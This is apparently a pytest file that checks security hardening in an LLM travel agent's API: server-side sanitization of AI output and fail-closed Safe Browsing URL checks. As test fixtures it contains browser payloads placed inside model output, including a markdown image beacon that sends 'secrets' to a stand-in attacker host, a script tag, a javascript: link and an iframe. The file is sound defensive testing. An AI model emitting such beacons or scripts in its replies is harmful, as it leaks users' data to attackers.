"""
Server-side egress / malicious-content hardening tests (red-team roadmap P1).

These lock in the fixes for the two gaps the assessment flagged:

  • LLM05 Improper Output Handling — the API streamed `final_plan` / `final_answer`
    to the browser WITHOUT the `output_sanitizer.sanitize_for_web` ring (it was
    wired into nothing; only the client's DOMPurify guarded the DOM). We now
    sanitize server-side at every egress point.
  • Step 4 fail-open — Google Safe Browsing returned [] (allow) when no key was
    configured. Under the API's fail-closed posture (security_strict_mode) it must
    block every URL instead.

All pure / offline — no LLM, no network (mirrors invariant #6).
"""

import asyncio

import pytest

from src.config.settings import settings


# ── Step 4: Safe Browsing fail-open vs fail-closed ────────────────────────────

class TestSafeBrowsingFailMode:
    def _check(self, urls):
        from src.agents.cyber_agent import CyberAgent
        agent = CyberAgent()
        return asyncio.run(agent.check_urls(urls))

    def test_fail_open_returns_no_blocks_without_key(self, monkeypatch):
        """CLI default: no key + not strict → nothing blocked (fail-open)."""
        monkeypatch.setattr(settings, "google_safe_browsing_key", None, raising=False)
        monkeypatch.setattr(settings, "security_strict_mode", False, raising=False)
        blocked = self._check(["http://evil.example/x", "https://booking.com/ok"])
        assert blocked == []

    def test_fail_closed_blocks_all_without_key(self, monkeypatch):
        """API posture: no key + strict → EVERY url is treated as malicious."""
        monkeypatch.setattr(settings, "google_safe_browsing_key", None, raising=False)
        monkeypatch.setattr(settings, "security_strict_mode", True, raising=False)
        urls = ["http://evil.example/x", "https://booking.com/ok"]
        blocked = self._check(urls)
        assert set(blocked) == set(urls), "strict mode must block every URL when no key"


# ── API egress: sanitize_for_web is actually wired into the output path ───────

class TestApiOutputSanitization:
    def test_deep_sanitize_defuses_nested_browser_payloads(self):
        from src.api.main import _deep_sanitize_web

        poisoned = {
            "final_plan": {
                "notes": "Great trip! ![x](http://attacker/c?d=secrets) <script>steal()</script>",
                "links": ["javascript:alert(1)", "https://booking.com/legit"],
            },
            "messages": [{"type": "ai", "content": "<iframe src=evil></iframe> enjoy"}],
        }
        out = _deep_sanitize_web(poisoned)

        notes = out["final_plan"]["notes"]
        assert "![x](" not in notes                      # auto-loading image beacon defused
        assert "<script>" not in notes                   # raw script stripped
        assert "javascript:" not in out["final_plan"]["links"][0]
        assert "<iframe" not in out["messages"][0]["content"]
        # Benign content survives unharmed.
        assert "https://booking.com/legit" in out["final_plan"]["links"][1]
        assert "enjoy" in out["messages"][0]["content"]

    def test_deep_sanitize_is_noop_on_clean_data(self):
        from src.api.main import _deep_sanitize_web

        clean = {"final_plan": {"notes": "3 days in Paris, visit the Louvre."}}
        assert _deep_sanitize_web(clean) == clean

    def test_last_ai_content_sanitizes_reply(self):
        from src.api.main import _last_ai_content

        class _Msg:
            def __init__(self, content):
                self.content = content
                self.type = "ai"

        class _State:
            values = {
                "cache_status": "miss",
                "messages": [_Msg("Here is your plan <script>x()</script>")],
            }

        reply = _last_ai_content(_State())
        assert "<script>" not in reply
        assert "Here is your plan" in reply

    def test_last_ai_content_sanitizes_cache_hit_answer(self):
        from src.api.main import _last_ai_content

        class _State:
            values = {
                "cache_status": "HIT",
                "cache_answer": "Cached plan ![p](http://attacker/c?d=x)",
                "messages": [],
            }

        reply = _last_ai_content(_State())
        assert "![p](" not in reply
